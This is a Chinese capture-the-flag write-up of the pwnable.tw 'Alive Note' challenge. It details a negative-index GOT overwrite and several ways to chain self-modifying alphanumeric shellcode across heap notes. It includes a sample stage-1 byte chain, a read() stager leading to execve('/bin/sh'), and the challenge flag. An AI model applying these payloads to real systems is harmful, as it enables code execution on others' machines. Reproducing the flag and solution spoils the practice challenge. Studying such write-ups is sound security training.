---
tags:
  - heap-buffer-overflow
  - alpha-shellcode
  - got-overwrite
platform: pwnable.tw
points: 350
arch: i386
libc: glibc-2.23
relro: partial
canary: yes
nx: no
pie: no
references:
  - https://pwnable.tw/challenge/
description: "越界索引写入可以覆盖 free GOT 条目，从而跳转到分布在多个堆 note 块中、相互链接的一串 3 字节字母数字 shellcode 片段。"
proof-of-concept: no
---

# Alive Note — pwnable.tw（350 分）

[← 返回 pwnable.tw 挑战索引](README.md)

> 最后 23 天，写下你的 shellcode。
>
> `nc chall.pwnable.tw 10300`
>
> Flag：`FLAG{Sh3llcoding_in_th3_n0t3_ch4in}`

## 题目概览

一个 32 位 i386 记事二进制（无 PIE、Partial RELRO、栈 Canary、**NX 禁用 / 堆可执行（RWX）**）。玩家可以添加、显示和删除存储在 notes 数组中的“名字”。每个名字会被 `strdup()` 到堆上（最多 8 字节），其内容被校验为**仅允许字母数字 + 空格**。这是 "Death Note" 挑战的升级版 —— 同样通过负索引覆盖 GOT，但字符集严格得多。

```bash
checksec:
  Arch:     i386-32-little
  RELRO:    Partial RELRO        # GOT writable
  Stack:    Canary found
  NX:       NX unknown           # GNU_STACK missing
  PIE:      No PIE (0x8048000)
  RWX:      Has RWX segments     # READ_IMPLIES_EXEC → heap is executable
```

`GNU_STACK` 程序头被设置为 RWE。在 i386 Linux 上，这会启用 `READ_IMPLIES_EXEC` personality 标志，使**所有可读页面（包括堆）都可执行**。这是从堆分配的 note 中运行 shellcode 的根本前提。

## 漏洞

### V1 — 负索引越界写/读（主要，可利用）

**根本原因：** 索引边界检查只验证**上界**（`idx > 10`），允许负索引访问 `notes[]` 数组之前的内存。

```c
// Simplified add_note / del_note
read_int();  // reads index via atoi()
if (idx > 10) { puts("Out of bound !!"); exit(0); }
notes[idx] = strdup(name_buf);  // negative idx → write before notes[]
// or
free(notes[idx]);               // negative idx → free arbitrary GOT entry's value
```

**关键偏移：**

```text
notes[]   @ 0x0804a080   (11 slots, index 0..10)
free@GOT  @ 0x0804a014
atoi@GOT  @ 0x0804a034
```

```text
index_free = (0x0804a014 - 0x0804a080) / 4 = -27
index_atoi = (0x0804a034 - 0x0804a080) / 4 = -19
```

**影响：**
- `add_note(-27, shellcode)` → `strdup()` 分配一个包含 shellcode 的堆块，该块的地址被写入 `free@GOT`。
- `delete_note(-27)` → 调用 `free(notes[-27])`，通过 `free@GOT`（此时指向该堆块）解析 → **跳转到堆上的 shellcode**。
- 入口处 `eax` 保存着被释放块的指针（即 shellcode 基址），这对自修改代码至关重要。

### V2 — 仅限字母数字的内容过滤器

**根本原因：** `add_note` 使用 `__ctype_b_loc()` 并带 `_ISalnum`（0x08）标志来逐字节校验名字。只有 `[0-9A-Za-z ]` 范围内的字节（ASCII `0x20`、`0x30-0x39`、`0x41-0x5a`、`0x61-0x7a`）能通过。

```c
// check() — per-byte validation
if (c == ' ') ok;
else if (__ctype_b_loc()[c] & 0x08) ok;  // _ISalnum
else return 0;  // "It must be a alnum name !!" → exit(-1)
```

**影响：** 诸如 `\xcd\x80`（`int 0x80`）、`\x2f`（`/`，位于 `/bin/sh` 中）、`\x0b`（`SYS_execve`）等标准 shellcode 字节被禁止。shellcode 必须完全由字母数字字节构造，这需要自修改技术。

### V3 — 8 字节 note 大小限制

每次 `strdup()` 最多复制 8 字节（7 个有效字节 + NUL 终止符）。由于堆分配器的最小块大小为 `0x10`，相邻 note 在堆上相隔 `0x10` 字节。shellcode 必须拆分成 6 字节片段，并用 2 字节跳转串联。

## 关键数据结构

### 堆块布局

每次通过 `strdup()` 分配 note 都会创建一个 `0x10` 字节的块：

```text
+0x00: prev_size (4 bytes)
+0x04: size = 0x11 (4 bytes, includes PREV_INUSE bit)
+0x08: user data (up to 8 bytes of alphanumeric shellcode)
```

相邻块位于 `base + N*0x10`。note 之间的 8 字节块头**不是可执行代码**，因此跳转必须越过它们。

### 跳转串联

每个 8 字节 note 包含约 6 字节有效 shellcode + 一条 2 字节条件跳转以到达下一个 note：

```text
[6 bytes shellcode] [jne/jno/jae +0x38]
```

使用的常见跳转操作码（均为字母数字）：
- `\x75\x38` — `jne +0x38`（操作码 `u8`，向前跳 `0x3a` 字节 = 跳过 3 个块头 + 2 字节，到达下一个 note 的代码）
- `\x71\x38` — `jno +0x38`
- `\x73\x38` — `jae +0x38`
- `\x74\x39` — `je +0x39`

跳转条件（在 `free` 准备或先前的 XOR 操作之后 ZF=0）确保条件分支总是被执行。

## 利用路径

所有解法都利用 V1（负索引 GOT 覆盖）结合可执行堆上的字母数字 shellcode。它们的不同之处在于 shellcode 的构造策略。

---

### 路径 A — 自修改字母数字 shellcode 链 → `read()` stager → `execve()`（主流）

**使用者：** 约 90% 的解法（59、278、370、550、583、644、821、1172、1780、2524、3498、5002、7905、8153、14106、17704、25916、36997 以及 exp.py）

**策略：** 在多个堆块中写入由条件跳转连接的一串字母数字 shellcode 片段。该链通过自修改把 `int 0x80`（`\xcd\x80`）修补到下游块中，然后执行 `read(0, buf, N)` 拉入不受限制的第二阶段 shellcode（`execve("/bin/sh", 0, 0)`）。

**步骤：**

1. **覆盖 `free@GOT`：** `add_note(-27, stage1_chunk0)` —— `strdup` 分配的块地址覆盖了 `free@GOT`。

2. **放置 shellcode 片段：** `add_note(0..N, fragment)` —— 每个片段是 6 字节字母数字机器码 + 2 字节跳转。间隔 note（3-4 个占位分配）填补有意义块之间的空隙。

3. **触发执行：** `delete_note(-27)` —— 调用 `free(notes[-27])`，跳转到堆上的 chunk0。

4. **Shellcode 链执行：**
   - 设置 `ecx` = 块基址（通过 `push eax; pop ecx` —— `eax` = 被释放的指针）
   - 设置 `edx` = 读取计数（例如 `push 0x7a; pop edx`）
   - 修补 `int 0x80`：使用 `xor byte ptr [ecx+offset], al` 及计算出的值，把字母数字字节（例如 `0x74 0x39`）变换为 `\xcd\x80`
   - 设置 `eax` = 3（`SYS_read`）：通过 `push imm8; pop eax; xor al, imm8`
   - 执行修补后的 `int 0x80` → `read(0, heap_base, 0x7a)`

5. **发送 stage-2：** NOP sled（`\x90` 或 `\x41`=`inc ecx`）+ 原始 `execve("/bin/sh", 0, 0)` shellcode。read 从链基址开始覆盖堆；执行会滑过 sled 进入真正的 shellcode。

**示例链（来自 exp.py）：**

```python
STAGE1 = [
    (-27, b"PYjzZSu8"),   # push eax; pop ecx; push 0x7a; pop edx; push ebx; jne
    (0,   b"4F0A5Su8"),   # xor al,0x46; xor [ecx+0x35],al; push ebx; jne
    (1,   b"fuck"),       # spacer (never executed)
    (2,   b"X4340t9"),    # pop eax; xor al,0x33; xor al,0x30; je (patched to int 0x80)
    (3,   b"XH0AFu6"),   # pop eax; dec eax; xor [ecx+0x46],al; jne
    (4,   b"0A60AWua"),   # xor [ecx+0x36],al; xor [ecx+0x57],al; jne
]
```

**修补 `int 0x80`：** 字节 `0x74 0x39`（位于 chunk2 偏移 +5,+6）被原地 XOR：
- `0x74 ^ 0xb9 = 0xCD` 且 `0x39 ^ 0xb9 = 0x80` → 产生 `\xcd\x80`
- 值 `0xb9` 通过 `xor al, 0x46` 作用于 `0xff` 得到（来自对 0 执行 `dec eax`）

**Stage 2：** `b"A" * 0x37 + execve_shellcode` —— `A` 字节（`0x41` = `inc ecx`）充当 NOP sled，使执行恰好落在 `execve` payload 上。

---

### 路径 B — `popad` 帧构造 → 通过内存 XOR 实现 `int 0x80`

**使用者：** 解法 278、5002、3498

路径 A 的**变体**，使用 `popad`（`0x61`，字母数字！）从精心构造的栈帧批量加载寄存器：

1. 按 `popad` 所需的正确顺序（EDI、ESI、EBP、ESP、EBX、EDX、ECX、EAX）将寄存器值压入栈。
2. 使用 `xor [reg+offset], ax/eax` 将 `int 0x80` 修补到内存中。
3. 执行 `popad` 一次设置所有寄存器，然后顺序落入修补后的 `int 0x80`。

这种方法更复杂，但避免了逐个设置寄存器。

---

### 路径 C — 通过 `show_note` 泄露 libc + 通过 GOT 覆盖发起系统调用

**使用者：** 解法 100、956

**策略：** 不构建 `read()` stager，而是泄露 libc 地址并直接调用 `system()`。

1. **泄露 libc：** `show_note(-N)` 读取 `notes[]` 之前的内存，命中 GOT 条目或其他 libc 指针。解析泄露的字节以计算 libc 基址。

2. **覆盖 `free@GOT`** 为交换寄存器并跳转到 `system()` 的堆 shellcode。

3. **用构造的输入触发：** `delete_note` 传递 `system()` 地址 + `"sh"` 字符串，途经 `atoi`/`read_int` 技巧；或者堆上的字母数字 shellcode 设置 `call [eax]`，其中 `eax = system`。

**缺点：** 更脆弱 —— 依赖特定的 libc 偏移和调用时的寄存器状态。

---

### 路径 D — 覆盖 `strlen@GOT` 绕过字母数字检查

**使用者：** 解法 3148

**策略：** 不编写字母数字 shellcode，而是通过覆盖 `strlen@GOT` 使字符过滤器失效。

1. **耗尽堆：** 用大量占位 `strdup` 分配，直到 wilderness 块的 size 字段包含有用的字节序列（例如 `\xc3\x41` = `ret; inc ecx`）。

2. **覆盖 `strlen@GOT`**（索引 -22），使其指向包含 `ret` 的堆地址 —— 使 `strlen()` 总是快速返回而不实际校验字符串。

3. **绕过过滤器后**，将任意（非字母数字）shellcode 字节写入堆 note。

4. **覆盖 `free@GOT`** 或 `atoi@GOT` 为 shellcode 地址，触发执行。

**缺点：** 需要精确的堆 grooming（数千次分配才能得到合适的 top-chunk 大小）。

---

### 路径 E — 直接 `execve`：通过 `popad` + `xor` 修补（无 read stager）

**使用者：** 解法 5002、25916

**策略：** 仅使用字母数字 shellcode 构建整个 `execve("/bin/sh", 0, 0)` 系统调用，不使用 `read()` stager。使用 `xor` 将 `/bin/sh` 字符串和 `int 0x80` 修补到内存中，再用 `popad` 加载所有寄存器：

1. 逐字节构造 `/bin/sh\x00` 字符串，使用 `push` + `xor`。
2. 通过 XOR 修补构造 `\xcd\x80`。
3. 设置 `eax=0xb`、`ebx=ptr_to_binsh`、`ecx=0`、`edx=0`。
4. 执行修补后的 `int 0x80`。

**缺点：** 需要多得多的 shellcode 块（15-50+），链复杂得多。

## 利用原语总结

| 原语 | 来源 | 可靠性 |
|-----------|--------|-------------|
| GOT 覆盖（`free`、`atoi`、`strlen`） | V1：负索引越界 | 确定性 |
| 堆代码执行 | RWX 堆（READ_IMPLIES_EXEC） | 确定性（仅 i386） |
| 自修改 shellcode | XOR 修补 `int 0x80` | 确定性 |
| `read()` stager（stage 1） | 字母数字链 → `read(0, buf, N)` | 确定性 |
| `execve("/bin/sh")`（stage 2） | 通过 `read()` 的不受限 shellcode | 确定性 |
| libc 泄露 | 使用负索引的 `show_note` | 确定性 |

## 字母数字指令参考

具有字母数字编码的关键 x86 指令：

| 指令 | 字节 | ASCII |
|------------|-------|-------|
| `push eax` | `50` | `P` |
| `push ecx` | `51` | `Q` |
| `push edx` | `52` | `R` |
| `push ebx` | `53` | `S` |
| `push esp` | `54` | `T` |
| `push ebp` | `55` | `U` |
| `pop eax` | `58` | `X` |
| `pop ecx` | `59` | `Y` |
| `pop edx` | `5a` | `Z` |
| `push imm8` | `6a xx` | `j` + 字母数字 |
| `inc ecx` | `41` | `A` |
| `inc edx` | `42` | `B` |
| `inc ebx` | `43` | `C` |
| `dec eax` | `48` | `H` |
| `dec ebx` | `4b` | `K` |
| `xor al, imm8` | `34 xx` | `4` + 字母数字 |
| `xor [ecx+off], al` | `30 41 xx` | `0A` + 字母数字 |
| `xor ax, imm16` | `66 35 xx xx` | `f5` + 字母数字 |
| `jne rel8` | `75 xx` | `u` + 字母数字 |
| `jno rel8` | `71 xx` | `q` + 字母数字 |
| `jae rel8` | `73 xx` | `s` + 字母数字 |
| `popad` | `61` | `a` |

## 解法题解

| 文件 | 主要路径 | 关键技术 | 备注 |
|------|-------------|---------------|-------|
| `59.md` | A | `jno` 链，XOR 自修改，带注释的 NASM | 包含完整汇编源码 |
| `100.md` | C | 通过 show 泄露 libc，通过寄存器交换调用 system() | 无 read stager —— 直接系统调用 |
| `185.md` | A | `popad` + `xor word [edx+eax*2+0x38],cx` | 使用计算寻址模式 |
| `278.md` | B | `popad` 帧 + XOR 修补 int 0x80 | Ruby 利用脚本 |
| `370.md` | A | 极简 —— "与 Death Note 相同，只是跳转" | 两行解释 |
| `550.md` | A | 基于 `popad`，精巧的寄存器链 | 使用负索引作间隔 |
| `583.md` | A | XOR `[ecx+off]` 修补 `int 0x80` | 干净的 Python 利用脚本 |
| `644.md` | A | 7 阶段链，`jae` 跳转 | 阶段文档完善 |
| `821.md` | A | `xor [ecx+0x31]` 修补，`jne` | 汇编 + 利用脚本 |
| `956.md` | C | 覆盖 `atoi@GOT`，libc 泄露，execve | 堆耗尽方法 |
| `1172.md` | A | `PYjAXGq8` 链，5 个 note | 最小化链 |
| `1780.md` | A | `jno 0x40` 跳转，`xor byte` 修补 | 阶段划分清晰 |
| `2524.md` | A | `jae` 跳转，9 个阶段 | 用递增 `inc edx` 构造系统调用号 |
| `3148.md` | D | 绕过 `strlen@GOT`，耗尽堆 | 完全绕过字母数字检查 |
| `3498.md` | A | 枚举有效字节，`popad` + XOR | 最详尽的合法字节分析 |
| `5002.md` | E | 完整 `popad` 帧，无 read stager | 原地构造 `int 0x80` + `/bin/sh` |
| `7905.md` | A | 附 Unicorn 验证的详细题解 | 文档最完善的解法 |
| `8153.md` | A | 中文题解，解释 XOR 修补 | 逐步的寄存器/内存追踪 |
| `14106.md` | A | 最小化 `jne 0x48` 链 | 简洁的策略描述 |
| `17704.md` | A | `jno 0x39` 链，9 个片段 | 使用 `dec edx; push edx; pop eax` |
| `25916.md` | A | `jno` 链，大量 XOR 修补 | 带独立 XOR 阶段的扩展链 |
| `36997.md` | A | `jne` 链，`pop ecx` stager | 引用外部题解供学习 |

## 文件

| 文件 | 描述 |
|------|-------------|
| `exp.py` | 可用的利用脚本（自包含，无 pwntools 依赖） |
| `desc.txt` | 题目描述 |
| `artifacts/alive_note` | 原始题目二进制（i386，未去符号） |
| `solution/*.md` | 社区题解（87 份解法） |
